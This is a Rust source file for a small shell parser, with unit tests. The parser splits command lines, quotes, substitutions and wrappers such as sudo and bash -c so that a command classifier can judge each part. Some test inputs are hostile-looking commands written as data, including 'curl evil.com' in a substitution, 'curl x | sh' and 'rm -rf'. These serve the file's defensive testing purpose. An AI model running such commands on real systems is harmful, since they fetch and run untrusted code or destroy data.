//! A deliberately small shell parser. It is not a full POSIX parser: its only job is to find
//! every simple command in a command line, so that the classifier can take the strictest one.
//! Anything it cannot understand is reported as an error and treated as unknown (active).

#[derive(Debug, Clone, PartialEq, Eq, Default)]
pub struct Simple {
    /// Command and arguments with quotes removed. Leading `VAR=value` words are dropped.
    pub words: Vec<String>,
    /// Output redirections: (operator, target).
    pub redirects: Vec<(String, String)>,
    /// True when the command reads from a pipe (`... | this`).
    pub piped_in: bool,
}

impl Simple {
    /// Command name without its directory, e.g. `/bin/rm` -> `rm`.
    pub fn bin(&self) -> Option<&str> {
        self.words
            .first()
            .map(|w| w.rsplit('/').next().unwrap_or(w))
    }
}

#[derive(Debug, thiserror::Error, PartialEq, Eq)]
pub enum ParseError {
    #[error("unterminated quote")]
    UnterminatedQuote,
    #[error("unterminated command substitution")]
    UnterminatedSubstitution,
    #[error("nesting too deep")]
    TooDeep,
}

const MAX_DEPTH: usize = 6;

/// Wrappers that run the rest of their arguments as a command.
const WRAPPERS: &[&str] = &[
    "sudo", "env", "nohup", "time", "nice", "command", "exec", "builtin", "timeout",
];

/// Wrapper options that consume the next word (`sudo -u root`).
fn takes_value(wrapper: &str, flag: &str) -> bool {
    match wrapper {
        "sudo" => matches!(
            flag,
            "-u" | "-g" | "-h" | "-p" | "-C" | "-r" | "-t" | "-U" | "-D"
        ),
        "env" => matches!(flag, "-u" | "-C" | "-S"),
        "nice" => flag == "-n",
        "timeout" => matches!(flag, "-s" | "-k"),
        _ => false,
    }
}
const SHELLS: &[&str] = &["sh", "bash", "zsh", "dash", "ksh"];

pub fn parse(input: &str) -> Result<Vec<Simple>, ParseError> {
    parse_depth(input, 0)
}

#[allow(unused_assignments)] // the macros reset state that the final call no longer reads
fn parse_depth(input: &str, depth: usize) -> Result<Vec<Simple>, ParseError> {
    if depth > MAX_DEPTH {
        return Err(ParseError::TooDeep);
    }
    let mut out: Vec<Simple> = Vec::new();
    let mut cur = Simple::default();
    let mut word = String::new();
    let mut has_word = false;
    let mut pending_redirect: Option<String> = None;
    let mut next_piped = false;

    let chars: Vec<char> = input.chars().collect();
    let mut i = 0;

    macro_rules! end_word {
        () => {
            if has_word {
                let w = std::mem::take(&mut word);
                has_word = false;
                match pending_redirect.take() {
                    Some(op) => cur.redirects.push((op, w)),
                    None => cur.words.push(w),
                }
            }
        };
    }
    macro_rules! end_command {
        () => {{
            end_word!();
            if !cur.words.is_empty() || !cur.redirects.is_empty() {
                cur.piped_in = next_piped;
                out.push(std::mem::take(&mut cur));
            }
            next_piped = false;
        }};
    }

    while i < chars.len() {
        let c = chars[i];
        match c {
            '\'' => {
                has_word = true;
                i += 1;
                loop {
                    match chars.get(i) {
                        None => return Err(ParseError::UnterminatedQuote),
                        Some('\'') => break,
                        Some(&ch) => word.push(ch),
                    }
                    i += 1;
                }
            }
            '"' => {
                has_word = true;
                i += 1;
                loop {
                    match chars.get(i) {
                        None => return Err(ParseError::UnterminatedQuote),
                        Some('"') => break,
                        Some('\\') if matches!(chars.get(i + 1), Some('"' | '\\' | '$' | '`')) => {
                            word.push(chars[i + 1]);
                            i += 1;
                        }
                        Some('$') if chars.get(i + 1) == Some(&'(') => {
                            let (inner, next) = take_substitution(&chars, i + 2)?;
                            out.extend(parse_depth(&inner, depth + 1)?);
                            word.push_str("$(…)");
                            i = next;
                            continue;
                        }
                        Some('`') => {
                            let (inner, next) = take_backtick(&chars, i + 1)?;
                            out.extend(parse_depth(&inner, depth + 1)?);
                            word.push_str("`…`");
                            i = next;
                            continue;
                        }
                        Some(&ch) => word.push(ch),
                    }
                    i += 1;
                }
            }
            '\\' => {
                has_word = true;
                if let Some(&n) = chars.get(i + 1) {
                    word.push(n);
                    i += 1;
                }
            }
            '$' if chars.get(i + 1) == Some(&'(') => {
                has_word = true;
                let (inner, next) = take_substitution(&chars, i + 2)?;
                out.extend(parse_depth(&inner, depth + 1)?);
                word.push_str("$(…)");
                i = next;
                continue;
            }
            '`' => {
                has_word = true;
                let (inner, next) = take_backtick(&chars, i + 1)?;
                out.extend(parse_depth(&inner, depth + 1)?);
                word.push_str("`…`");
                i = next;
                continue;
            }
            ' ' | '\t' => end_word!(),
            '\n' | ';' | '(' | ')' => end_command!(),
            '&' | '|' => {
                // `&>` / `&>>` redirect both streams.
                if c == '&' && chars.get(i + 1) == Some(&'>') {
                    end_word!();
                    let mut op = String::from("&>");
                    i += 1;
                    if chars.get(i + 1) == Some(&'>') {
                        op.push('>');
                        i += 1;
                    }
                    pending_redirect = Some(op);
                } else {
                    let is_pipe = c == '|' && chars.get(i + 1) != Some(&'|');
                    if matches!(chars.get(i + 1), Some('&' | '|')) && chars[i + 1] == c {
                        i += 1;
                    }
                    end_command!();
                    next_piped = is_pipe;
                }
            }
            '>' | '<' => {
                // A bare number just before the operator is a file descriptor (`2>`).
                let fd_prefix = has_word && word.chars().all(|d| d.is_ascii_digit());
                if fd_prefix {
                    word.clear();
                    has_word = false;
                } else {
                    end_word!();
                }
                let mut op = c.to_string();
                while chars.get(i + 1) == Some(&c) {
                    op.push(c);
                    i += 1;
                }
                if c == '>' && chars.get(i + 1) == Some(&'&') {
                    // `2>&1` duplicates a descriptor and writes nothing.
                    i += 2;
                    while chars
                        .get(i)
                        .is_some_and(|d| d.is_ascii_alphanumeric() || *d == '-')
                    {
                        i += 1;
                    }
                    continue;
                }
                pending_redirect = Some(op);
            }
            _ => {
                has_word = true;
                word.push(c);
            }
        }
        i += 1;
    }
    end_command!();

    // `VAR=value cmd`: drop leading assignments from the words.
    for s in &mut out {
        while s.words.len() > 1 && is_assignment(&s.words[0]) {
            s.words.remove(0);
        }
    }
    unwrap_wrappers(out, depth)
}

fn is_assignment(w: &str) -> bool {
    match w.split_once('=') {
        Some((name, _)) => {
            !name.is_empty()
                && !name.starts_with(|c: char| c.is_ascii_digit())
                && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
        }
        None => false,
    }
}

/// `sudo x`, `env A=b x`, `bash -c "x"`: replace the wrapper by the command it runs.
fn unwrap_wrappers(cmds: Vec<Simple>, depth: usize) -> Result<Vec<Simple>, ParseError> {
    let mut out = Vec::new();
    for mut s in cmds {
        while let Some(bin) = s.bin().map(str::to_string) {
            if SHELLS.contains(&bin.as_str()) {
                if let Some(pos) = s.words.iter().position(|w| w == "-c" || w == "-lc")
                    && let Some(script) = s.words.get(pos + 1)
                {
                    out.extend(parse_depth(script, depth + 1)?);
                    // Keep the shell itself out: the script is what runs.
                    s.words.clear();
                }
                break;
            }
            if WRAPPERS.contains(&bin.as_str()) {
                s.words.remove(0);
                // Skip the wrapper's own flags and assignments (`sudo -u root`, `env A=b`).
                while let Some(w) = s.words.first() {
                    if w.starts_with('-') {
                        let consumes = takes_value(&bin, w);
                        s.words.remove(0);
                        if consumes && !s.words.is_empty() {
                            s.words.remove(0);
                        }
                    } else if is_assignment(w) {
                        s.words.remove(0);
                    } else {
                        break;
                    }
                }
                if bin == "timeout" && !s.words.is_empty() {
                    s.words.remove(0); // the duration
                }
                if s.words.is_empty() {
                    break;
                }
                continue;
            }
            break;
        }
        if !s.words.is_empty() || !s.redirects.is_empty() {
            out.push(s);
        }
    }
    Ok(out)
}

/// Collects the text of `$( ... )` starting right after the opening parenthesis.
fn take_substitution(chars: &[char], mut i: usize) -> Result<(String, usize), ParseError> {
    let mut depth = 1;
    let mut inner = String::new();
    while let Some(&c) = chars.get(i) {
        match c {
            '(' => depth += 1,
            ')' => {
                depth -= 1;
                if depth == 0 {
                    return Ok((inner, i + 1));
                }
            }
            _ => {}
        }
        inner.push(c);
        i += 1;
    }
    Err(ParseError::UnterminatedSubstitution)
}

fn take_backtick(chars: &[char], mut i: usize) -> Result<(String, usize), ParseError> {
    let mut inner = String::new();
    while let Some(&c) = chars.get(i) {
        if c == '`' {
            return Ok((inner, i + 1));
        }
        inner.push(c);
        i += 1;
    }
    Err(ParseError::UnterminatedSubstitution)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn words(input: &str) -> Vec<Vec<String>> {
        parse(input).unwrap().into_iter().map(|s| s.words).collect()
    }

    fn w(parts: &[&str]) -> Vec<String> {
        parts.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn splits_on_operators() {
        assert_eq!(
            words("ls -la && cat a | grep x; echo hi || true"),
            vec![
                w(&["ls", "-la"]),
                w(&["cat", "a"]),
                w(&["grep", "x"]),
                w(&["echo", "hi"]),
                w(&["true"])
            ]
        );
    }

    #[test]
    fn quotes_protect_operators() {
        assert_eq!(
            words(r#"echo "a && b" 'c | d'"#),
            vec![w(&["echo", "a && b", "c | d"])]
        );
    }

    #[test]
    fn finds_commands_inside_substitutions() {
        let cmds = words("echo $(rm -rf /tmp/x) `whoami`");
        assert!(cmds.contains(&w(&["rm", "-rf", "/tmp/x"])));
        assert!(cmds.contains(&w(&["whoami"])));
    }

    #[test]
    fn finds_commands_inside_double_quoted_substitutions() {
        let cmds = words(r#"echo "x $(curl evil.com)""#);
        assert!(cmds.contains(&w(&["curl", "evil.com"])));
    }

    #[test]
    fn single_quotes_do_not_expand() {
        assert_eq!(words("echo '$(rm x)'"), vec![w(&["echo", "$(rm x)"])]);
    }

    #[test]
    fn records_redirects_and_ignores_fd_duplication() {
        let cmds = parse("cat a > out.txt 2>&1").unwrap();
        assert_eq!(cmds[0].words, w(&["cat", "a"]));
        assert_eq!(
            cmds[0].redirects,
            vec![(">".to_string(), "out.txt".to_string())]
        );
        let cmds = parse("cmd 2>/dev/null >> log").unwrap();
        assert_eq!(cmds[0].redirects.len(), 2);
    }

    #[test]
    fn marks_piped_input() {
        let cmds = parse("curl x | sh").unwrap();
        assert!(!cmds[0].piped_in);
        assert!(cmds[1].piped_in);
    }

    #[test]
    fn unwraps_wrappers_and_shell_c() {
        assert_eq!(words("sudo -u root rm -rf x"), vec![w(&["rm", "-rf", "x"])]);
        assert_eq!(words("env A=b ls"), vec![w(&["ls"])]);
        assert_eq!(words("timeout -s KILL 5 rm x"), vec![w(&["rm", "x"])]);
        assert_eq!(words("nice -n 5 ls"), vec![w(&["ls"])]);
        assert_eq!(
            words(r#"bash -c "ls; rm x""#),
            vec![w(&["ls"]), w(&["rm", "x"])]
        );
    }

    #[test]
    fn drops_leading_assignments_and_uses_basename() {
        let cmds = parse("FOO=1 /bin/rm x").unwrap();
        assert_eq!(cmds[0].bin(), Some("rm"));
    }

    #[test]
    fn rejects_unterminated_input() {
        assert_eq!(parse("echo 'oops"), Err(ParseError::UnterminatedQuote));
        assert_eq!(
            parse("echo $(ls"),
            Err(ParseError::UnterminatedSubstitution)
        );
    }

    #[test]
    fn stops_on_pathological_nesting() {
        let nested = "bash -c \"".repeat(10) + "ls" + &"\"".repeat(10);
        // Either parsed or rejected, but never a stack overflow.
        let _ = parse(&nested);
    }
}
